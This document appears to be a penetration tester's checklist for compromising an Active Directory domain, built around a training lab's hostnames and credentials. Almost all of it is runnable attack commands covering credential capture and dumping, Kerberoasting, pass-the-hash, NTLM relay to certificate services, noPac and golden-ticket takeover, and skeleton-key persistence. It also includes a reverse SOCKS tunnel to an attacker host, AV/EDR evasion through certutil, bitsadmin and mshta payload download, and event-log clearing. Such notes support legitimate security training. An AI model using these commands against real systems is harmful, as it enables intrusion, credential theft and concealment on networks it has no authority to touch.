# 🏰 Active Directory Exploitation Checklist (No Creds → Domain Dominance)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

## 🌐 Phase 1: External Recon & Initial Foothold (No Credentials)
- [ ] **Network Discovery:** `nmap -sC -sV -p- 172.16.5.0/23` *(Identify DCs, port 88, 389, 445, 5985)*
- [ ] **Check SMB Signing:** `cme smb 172.16.5.0/23 --gen-relay-list targets.txt` *(If False, NTLM Relay is possible)*
- [ ] **Null Session Check:** `rpcclient -U "" -N 172.16.5.5` → `enumdomusers` *(Look for anonymous access)*
- [ ] **LLMNR/NBT-NS Poisoning:** Run `responder -I tun0 -wrf` *(Wait for hosts to broadcast and capture NTLMv2 hashes)*
- [ ] **AS-REP Roasting (No Creds):** `impacket-GetNPUsers.py inlanefreight.local/ -usersfile users.txt -format hashcat -outputfile asrep.hashes`
- [ ] **Initial Exploitation:** Check for web vulns (File Upload, SQLi) or legacy exploits (MS17-010, MS08-067) to get a low-priv shell.

## 🪟 Phase 2: Local Privilege Escalation (Getting SYSTEM on Host 1)
*(Condensed from your Windows Privesc list)*
- [ ] **Check Privileges:** `whoami /priv` *(Look for `SeImpersonatePrivilege` → PrintSpoofer/JuicyPotato)*
- [ ] **Check OS/Patches:** `systeminfo` → Run `windows-exploit-suggester.py` or `Watson`
- [ ] **AlwaysInstallElevated:** `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` *(If 0x1, generate malicious MSI)*
- [ ] **Service Misconfigs:** Check for Unquoted Service Paths or Modifiable Service Binaries using `accesschk.exe`
- [ ] **Scheduled Tasks:** `schtasks /query /fo LIST /v` *(Look for tasks running as SYSTEM executing writable scripts)*
- [ ] **Automated Check:** Run `winpeas.exe` or `PrivescCheck.ps1`

## 🗺️ Phase 3: Internal AD Enumeration (Low-Priv Domain User)
- [ ] **Identify Current Context:** `whoami /all`, `net user %USERNAME% /domain`, `net group "Domain Computers" /domain`
- [ ] **CME Domain Recon:** 
  - [ ] `cme smb 172.16.5.5 -u forend -p Klmcargo2 --users`
  - [ ] `cme smb 172.16.5.5 -u forend -p Klmcargo2 --groups`
  - [ ] `cme smb 172.16.5.5 -u forend -p Klmcargo2 --pass-pol` *(Crucial for safe password spraying)*
  - [ ] `cme smb 172.16.5.5 -u forend -p Klmcargo2 --shares`
- [ ] **Password Spraying:** `cme smb 172.16.5.5 -u users.txt -p passwords.txt --no-bruteforce --continue-on-success`
- [ ] **BloodHound Collection:** 
  - *Linux:* `bloodhound-python -u forend -p Klmcargo2 -d inlanefreight.local -dc 172.16.5.5 -c all`
  - *Windows:* `.\SharpHound.exe -c All --zipfilename BH_Collect`

## 🔑 Phase 4: Credential Harvesting & Dumping
- [ ] **Local SAM/LSA Dump:** `cme smb 172.16.5.0/23 -u forend -p Klmcargo2 --sam --lsa`
- [ ] **LSASS Memory Dump:** `cme smb 172.16.5.0/23 -u forend -p Klmcargo2 -M nanodump` *(Preferred over procdump for OPSEC)*
- [ ] **LAPS Passwords:** `cme ldap 172.16.5.5 -u forend -p Klmcargo2 -M laps`
- [ ] **GPP Passwords:** `cme smb 172.16.5.5 -u forend -p Klmcargo2 -M gpp_password` & `gpp_autologin`
- [ ] **Kerberoasting:** `cme ldap 172.16.5.5 -u forend -p Klmcargo2 --kerberoasting kerb_hashes.txt` → `hashcat -m 13100`
- [ ] **File System Hunting:** `findstr /si 'password' *.xml *.ini *.txt *.config` *(Check `unattend.xml`, `web.config`)*
- [ ] **Snaffler Run:** `Snaffler.exe -s -d inlanefreight.local -o snaffler.log -v data` *(Finds KeePass, SSH keys, certs)*

## 🔀 Phase 5: Lateral Movement
- [ ] **Pass-The-Hash (PTH):** `cme smb 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe`
- [ ] **Pass-The-Ticket (PTT):** Export `.ccache` (Linux) or `.kirbi` (Windows) and set `KRB5CCNAME` or use `Rubeus.exe ptt /ticket:...`
- [ ] **Remote Execution:** 
  - [ ] `cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "whoami"` *(WMIExec/SMBExec)*
  - [ ] `cme winrm 172.16.5.25 -u forend -p Klmcargo2 -X "whoami"` *(Often less monitored)*
- [ ] **MSSQL Exploitation:** `cme mssql 172.16.5.25 -u forend -p Klmcargo2 -x "whoami"` *(If xp_cmdshell is enabled)*
- [ ] **Pivoting:** Setup Chisel/Socks proxy: `cme smb 172.16.5.25 -u forend -p Klmcargo2 -x "C:\temp\chisel.exe client 172.16.5.200:8080 R:socks"`

## 🎯 Phase 6: Advanced AD Abuse (The Real Privesc)
- [ ] **ACL Abuse (Check BloodHound):**
  - [ ] **ForceChangePassword:** `net user 172.16.5.25 <newpass> /domain`
  - [ ] **GenericAll/GenericWrite:** Add user to group, or write a malicious SPN for Kerberoasting.
  - [ ] **WriteDACL:** Grant yourself `GenericAll` over the target object.
- [ ] **Delegation Attacks:**
  - [ ] **Unconstrained Delegation:** Wait for a DA to authenticate to the compromised host, then extract TGT from memory (`Rubeus.exe dump`).
  - [ ] **Constrained Delegation:** Use `Rubeus.exe s4u` to impersonate a user to a specific service.
  - [ ] **Resource-Based Constrained Delegation (RBCD):** If you have `GenericWrite` on a computer object, configure it to trust a machine account you control, then S4U2Proxy.
- [ ] **ADCS (Certificate Services) Abuse:**
  - [ ] **ESC1:** Request a certificate with `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` and `Client Authentication` EKU.
  - [ ] **ESC8 (PetitPotam):** `ntlmrelayx.py -t http://<CA_IP>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController` → Trigger with `impacket-petitpotam.py 172.16.5.200 172.16.5.5`

## 👑 Phase 7: Domain Dominance & Persistence
- [ ] **DCSync Attack:** `cme smb 172.16.5.5 -u <compromised_user> -p Klmcargo2 --ntds` *(Requires Replicating Directory Changes rights)*
- [ ] **NoPac / SamAccountName Spoofing:** `impacket-noPac.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host <DC_HOSTNAME> -shell --impersonate administrator`
- [ ] **Golden Ticket:** Forge TGT using `krbtgt` hash (`Rubeus.exe golden` or `ticketer.py`)
- [ ] **Silver Ticket:** Forge TGS for specific services (e.g., CIFS, HTTP) using machine account hash.
- [ ] **Skeleton Key:** Inject universal password into LSASS (`mimikatz # misc::skeleton`)
- [ ] **DSRM Password:** Extract and set the local Administrator password on the DC for out-of-band access.

## 🤖 Phase 8: Automated Safety Nets & OPSEC
- [ ] **CME Database Management:** Regularly run `cmedb` → `export creds detailed /tmp/creds.json` to avoid losing captured hashes.
- [ ] **OPSEC Cleanup:** 
  - [ ] Delete uploaded tools (`del C:\temp\*`)
  - [ ] Clear event logs *only if authorized* (`wevtutil cl Security`)
  - [ ] Remove malicious ACLs or SPNs added during the attack.
- [ ] **Cross-Check:** Run `cme smb 172.16.5.0/23 -u <newly_found_admin> -p <newly_found_pass> --local-auth` to find password reuse across the entire network.

---

### 💡 Pro-Tips for AD Execution:
1. **The CME Color Code is your compass:** Green `[+]` means valid creds. Magenta `(Pwn3d!)` means you are Local Admin. **Always chase the Magenta.**
2. **Never spray blindly:** Always run `cme smb ACADEMY-EA-DC01 -u forend -p Klmcargo2 --pass-pol` first. If the lockout threshold is 3, and a user has 2 bad attempts (`badpwdcount`), **do not spray them**.
3. **LOLBAS for Evasion:** If `cme` or `mimikatz` is blocked by AV/EDR, fall back to native Windows tools: `certutil -urlcache`, `bitsadmin /transfer`, or `mshta.exe` to execute payloads.
4. **BloodHound is not optional:** 90% of complex AD privilege escalations (ACLs, Delegation, ADCS) are found visually in BloodHound faster than manual CLI enumeration.
5. **Use `--no-bruteforce` in CME:** When spraying with a user file and password file, this flag tests *one password against all users* before moving to the next password, preventing mass account lockouts.

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

